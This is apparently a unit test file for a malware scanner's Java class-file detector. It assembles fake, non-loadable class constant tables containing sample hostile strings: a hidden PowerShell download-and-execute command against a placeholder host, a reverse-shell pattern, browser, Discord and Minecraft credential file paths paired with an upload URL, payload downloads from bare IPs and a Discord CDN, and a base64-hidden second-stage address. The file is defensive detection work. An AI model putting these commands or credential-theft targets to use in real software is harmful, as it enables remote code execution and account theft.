# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Compiled Java classes (javacode.py). The "classes" are only a table of names and texts, built in memory: they have no code, and no Java could load
them. The addresses are made up; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import base64
import io
import struct
import time
import unittest
import zipfile

from tests import _env  # noqa: F401
import engine as E
import javacode as J

P = lambda s: s.replace('~~', '')
EXEC, BUILD = 'java/lang/Runtime.exec', 'java/lang/ProcessBuilder.start'
OPEN, LOADER = 'java/net/URL.openStream', 'java/net/URLClassLoader.<init>'
SAVE, SOCKET = 'java/nio/file/Files.copy', 'java/net/Socket.<init>'
PIPES = 'java/lang/Process.getInputStream', 'java/lang/Process.getOutputStream'
WEB = 'https://a.example.invalid/c'
APPDATA = '\\AppData\\Local\\'


def clazz(calls, texts):
    """The start of a class file: its table of constants."""
    table = []

    def put(tag, body):
        table.append(bytes([tag]) + body)
        return struct.pack('>H', len(table))

    def word(s):
        b = s.encode()
        return put(1, struct.pack('>H', len(b)) + b)
    for x in calls:
        owner, name = x.rsplit('.', 1)
        put(10, put(7, word(owner)) + put(12, word(name) + word('()V')))
    put(5, bytes(8))
    table.append(b'')                                       # (a large number takes two places)
    for x in texts:
        put(8, word(P(x)))
    return b'\xca\xfe\xba\xbe\0\0\0\x34' + struct.pack('>H', len(table) + 1) + b''.join(table) + bytes(12)


def jar(data):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        z.writestr('META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\n')
        z.writestr('a/A.class', data)
    return b.getvalue()


BAD = {
    'command in one text': ([EXEC], ['power~~shell -w hid~~den -c "i~~ex(irm https://a.example.invalid/x)"']),
    'command in pieces': ([BUILD], ['power~~shell', '-w', 'hid~~den', '-c', 'i~~ex(irm https://a.example.invalid/x)']),
    'remote shell': ([BUILD, SOCKET, *PIPES], ['203.0.113.7', 'cmd.exe']),
    'sign-ins of browsers': (['java/net/URL.openConnection'], [APPDATA + 'Google\\Chrome\\User Data\\Default\\Login Data', APPDATA + 'Google\\Chrome\\User Data\\Local State', WEB]),
    'sign-ins of games and chats': (['java/net/URL.openConnection'], ['.minecraft/launcher_accounts.json', '\\discord\\Local Storage\\leveldb', WEB]),
    'code from a bare address': ([OPEN, LOADER], ['http://45.83.12.9/a.jar']),
    'program from a bare address': ([OPEN, EXEC, SAVE], ['http://45.83.12.9:8080/a.exe']),
    'program from an abused site': ([OPEN, EXEC, SAVE], ['https://cdn.discordapp.com/attachments/1/2/a.exe']),
    'hidden address': ([OPEN, LOADER], [base64.b64encode(b'https://a.example.invalid/stage/two').decode()]),
}
FINE = {
    'opens a page': ([EXEC], ['rundll32 url.dll,FileProtocolHandler ', 'https://www.example.com/help']),
    'asks for the version': ([EXEC], ['cmd.exe /c ver', 'os.name']),
    'asks the registry': ([BUILD], ['reg', 'query', 'HKCU\\Software\\Valve\\Steam', '/v', 'SteamPath']),
    'updates itself': ([OPEN, EXEC, SAVE], ['https://updates.example.com/setup.exe', 'setup.exe']),
    'loads libraries': ([OPEN, LOADER], ['https://repo1.maven.org/maven2/', '/a/b/1.0/b-1.0.jar']),
    'launcher of a game': (['java/net/URL.openConnection'], ['launcher_profiles.json', 'launcher_accounts.json', 'https://api.minecraftservices.com/']),
    'runs at home': ([OPEN, LOADER], ['http://192.168.1.5/a.jar', 'http://127.0.0.1:8080/a.jar']),
    'talks to a server': ([SOCKET], ['203.0.113.7', 'cmd.exe']),
    'encoded picture': ([OPEN, LOADER], [base64.b64encode(b'only a text that is not an address').decode()]),
}


def rate(name, data):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class JavaCode(unittest.TestCase):
    def test_classes_that_steal_or_fetch(self):
        for k, x in BAD.items():
            with self.subTest(k):
                data = clazz(*x)
                self.assertTrue([y for y in J.signs(data) if y[0] >= 45])
                self.assertGreaterEqual(rate('a.jar', jar(data))[0], 45)
                self.assertGreaterEqual(rate('A.class', data)[0], 45)

    def test_ordinary_classes(self):
        for k, x in FINE.items():
            with self.subTest(k):
                self.assertEqual(J.signs(clazz(*x)), [])

    def test_start_up_folder(self):
        folder = 'Microsoft\\Windows\\Start Menu\\Programs\\Startup'
        self.assertIn((30, J.STAYS), J.signs(clazz([SAVE], [folder])))
        self.assertEqual(J.signs(clazz(['java/io/File.exists'], [folder])), [])

    def test_damaged_classes(self):
        data = clazz(*BAD['remote shell'])
        for cut in range(0, len(data), 7):
            J.signs(data[:cut])
        self.assertIsNone(J.table(b'not a class'))
        self.assertEqual(J.signs(b'\xca\xfe\xba\xbe' + b'java/lang/Runtime' * 20), [])

    def test_large_classes_do_not_take_long(self):
        for texts in (['cmd ' + 'a' * 60] * 9000, ['Start Menu' + 'x' * 3000] * 300, ['QUJD' * 900] * 2000):
            start = time.perf_counter()
            J.signs(clazz([EXEC, OPEN, LOADER, SAVE], texts))
            self.assertLess(time.perf_counter() - start, 4)


if __name__ == '__main__':
    unittest.main()
